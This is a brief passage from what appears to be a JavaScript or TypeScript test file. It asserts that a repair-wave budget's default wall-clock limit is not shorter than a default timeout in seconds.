    DEFAULT_REPAIR_WAVE_BUDGET.maxWallSec >= DEFAULT_TIMEOUT_MS / 1000,
    `Repair wave default maxWallSec (${DEFAULT_REPAIR_WAVE_BUDGET.maxWallSec}) must not drop below DEFAULT_TIMEOUT_MS (${DEFAULT_TIMEOUT_MS / 1000}s)`
  );
});
